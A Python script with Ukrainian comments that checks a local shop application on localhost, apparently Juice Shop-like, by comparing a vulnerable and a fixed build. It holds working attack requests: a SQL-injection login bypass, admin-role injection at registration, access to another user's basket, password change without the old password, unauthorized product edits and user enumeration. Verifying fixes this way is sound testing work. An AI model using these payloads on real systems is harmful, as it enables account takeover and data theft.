# ручна перевірка вразливостей на своєму стенді
# порт 3000 вразлива версія, 3001 виправлена
# усі дані тестові, після перевірки все повертається назад
import base64
import time
import json
import sys
import urllib.request as u
import urllib.error

port = sys.argv[1] if len(sys.argv) > 1 else "3000"
B = "http://127.0.0.1:" + port


def call(method, path, token=None, body=None):
    h = {"Content-Type": "application/json"}
    if token:
        h["Authorization"] = "Bearer " + token
    data = json.dumps(body).encode() if body is not None else None
    req = u.Request(B + path, data=data, headers=h, method=method)
    try:
        r = u.urlopen(req, timeout=10)
        return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()


def login(email, password):
    s, b = call("POST", "/rest/user/login", body={"email": email, "password": password})
    return json.loads(b)["authentication"] if s == 200 else None


def role_of(token):
    return json.loads(base64.b64decode(token.split(".")[1] + "=="))["data"]["role"]


# два тестові покупці (якщо вже є, реєстрація просто не вдасться, вхід все одно спрацює)
for e, p in [("alice@test.local", "Alice-Pass-123"), ("bob@test.local", "Bob-Pass-123")]:
    call("POST", "/api/Users", body={"email": e, "password": p, "passwordRepeat": p, "securityAnswer": "x"})
alice = login("alice@test.local", "Alice-Pass-123")
bob = login("bob@test.local", "Bob-Pass-123")



def show(name, s, text=""):
    if s in (200, 201) and text:
        print(name, "| код", s, "| АТАКА ВДАЛАСЬ:", text)
    else:
        print(name, "| код", s, "| відхилено")


print("стенд", B, "\n")

s, b = call("POST", "/rest/user/login", body={"email": "' OR true--", "password": "x"})
text = ""
if s == 200:
    d = json.loads(b)["authentication"]
    text = "увійшли як " + d["umail"] + ", роль " + role_of(d["token"])
show("T-01 sql-ін'єкція у вході", s, text)

s, b = call("POST", "/api/Users", body={"email": f"evil-{int(time.time())}@test.local", "password": "Evil-Pass-123", "passwordRepeat": "Evil-Pass-123", "securityAnswer": "z", "role": "admin"})
role = json.loads(b)["data"]["role"]
# у виправленій версії реєстрація проходить, але роль звичайна
if role == "admin":
    show("T-02 реєстрація з роллю admin", s, "створено адміна")
else:
    print("T-02 реєстрація з роллю admin | код", s, "| роль не дали, створено", role)

s, b = call("GET", "/rest/basket/" + str(bob["bid"]), token=alice["token"])
show("T-05 чужий кошик", s, "Alice бачить кошик Bob")

s, b = call("GET", "/rest/user/change-password?new=New-Pass-999&repeat=New-Pass-999", token=alice["token"])
show("T-07 зміна пароля без поточного", s, "пароль змінено")
if s == 200:
    call("GET", "/rest/user/change-password?new=Alice-Pass-123&repeat=Alice-Pass-123", token=alice["token"])

# товар пробуємо змінити без входу і від імені покупця
old = json.loads(call("GET", "/api/Products/1")[1])["data"]["name"]
for who, token in [("без входу", None), ("покупцем", alice["token"])]:
    s, b = call("PUT", "/api/Products/1", token=token, body={"name": "test"})
    show("T-20 зміна товару " + who, s, "назва тепер test")
    if s == 200:
        call("PUT", "/api/Products/1", token=token, body={"name": old})

for path in ["/api/Users", "/rest/user/authentication-details", "/api/Users/1"]:
    s, b = call("GET", path, token=alice["token"])
    text = ""
    if s == 200:
        d = json.loads(b)["data"]
        text = "записів " + str(len(d)) if isinstance(d, list) else "видно " + d["email"]
    show("T-21 " + path, s, text)
